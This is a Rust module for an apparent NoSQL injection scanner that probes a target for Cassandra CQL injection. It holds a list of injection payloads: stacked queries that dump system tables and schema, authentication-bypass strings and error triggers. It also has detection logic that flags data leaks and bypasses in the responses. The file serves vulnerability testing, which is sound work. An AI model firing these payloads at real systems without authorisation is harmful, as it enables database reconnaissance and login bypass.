use nosqlmap_module_api::{
    self as nosqlmap, async_trait,
    discovery::{EntryPoint, Observation},
    rmp_serde,
    wit_helpers::execute_injection,
};

struct CassandraExplorer;

#[async_trait]
impl nosqlmap::Module for CassandraExplorer {
    async fn new() -> Self {
        Self
    }

    async fn handle_exploration(
        &mut self,
        target: EntryPoint,
    ) -> nosqlmap::Result {
        let mut observations = Vec::new();
        let baseline = execute_injection(
            &target.provider,
            target.handle,
            target.original_value.clone(),
        )
        .await
        .ok();

        let vectors = vec![
            (
                "Cassandra CQL (System)",
                "'; SELECT * FROM system.local; --",
            ),
            (
                "Cassandra CQL (Schema)",
                "'; SELECT * FROM system_schema.keyspaces; --",
            ),
            (
                "Cassandra Auth Bypass (Comment)",
                "admin' ALLOW FILTERING --",
            ),
            ("Cassandra IN Operator Bypass", "admin', 'root"),
            ("Cassandra Error-Based (Quote)", "'"),
        ];

        for (title, payload) in vectors {
            let p_bytes = payload.as_bytes().to_vec();
            if let Ok(res) = execute_injection(
                &target.provider,
                target.handle,
                p_bytes.clone(),
            )
            .await
            {
                let body = String::from_utf8_lossy(&res.body).to_lowercase();

                let has_signature = (body.contains("cluster_name")
                    && body.contains("data_center"))
                    || (body.contains("keyspace_name")
                        && body.contains("durable_writes"))
                    || body.contains("syntaxexception")
                    || body.contains("mismatched input")
                    || body.contains("unconfigured column");

                let is_different = baseline
                    .as_ref()
                    .map(|b| !res.is_similar_to(b))
                    .unwrap_or(true);

                let auth_bypassed = payload.contains("admin")
                    && res.status == 200
                    && baseline
                        .as_ref()
                        .map(|b| b.status != 200)
                        .unwrap_or(true);
                let data_extracted = payload.contains("root")
                    && is_different
                    && body.contains("admin")
                    && body.contains("role");

                if (has_signature && is_different)
                    || auth_bypassed
                    || data_extracted
                {
                    observations.push(Observation {
                        title: title.to_string(),
                        payload: payload.to_string(),
                        description: "Cassandra CQL injection confirmed via system table leak and structural response change.".to_string(),
                        is_vulnerable: true,
                        evidence_true: Some(res.body),
                        evidence_false: baseline.as_ref().map(|b| b.body.clone()),
                    });
                }
            }
        }

        Ok(rmp_serde::to_vec(&observations).unwrap())
    }
}

use nosqlmap_module_api::manifest::{Manifest, Metadata};

nosqlmap::register_module!(
    CassandraExplorer,
    manifest = Manifest {
        produces: &[nosqlmap::report::SCAN_OBSERVATIONS_PROTOCOL],
        ..Manifest::new(Metadata {
            can_explore: true,
            ..Metadata::new("Cassandra Vulnerability Explorer")
        })
    },
);
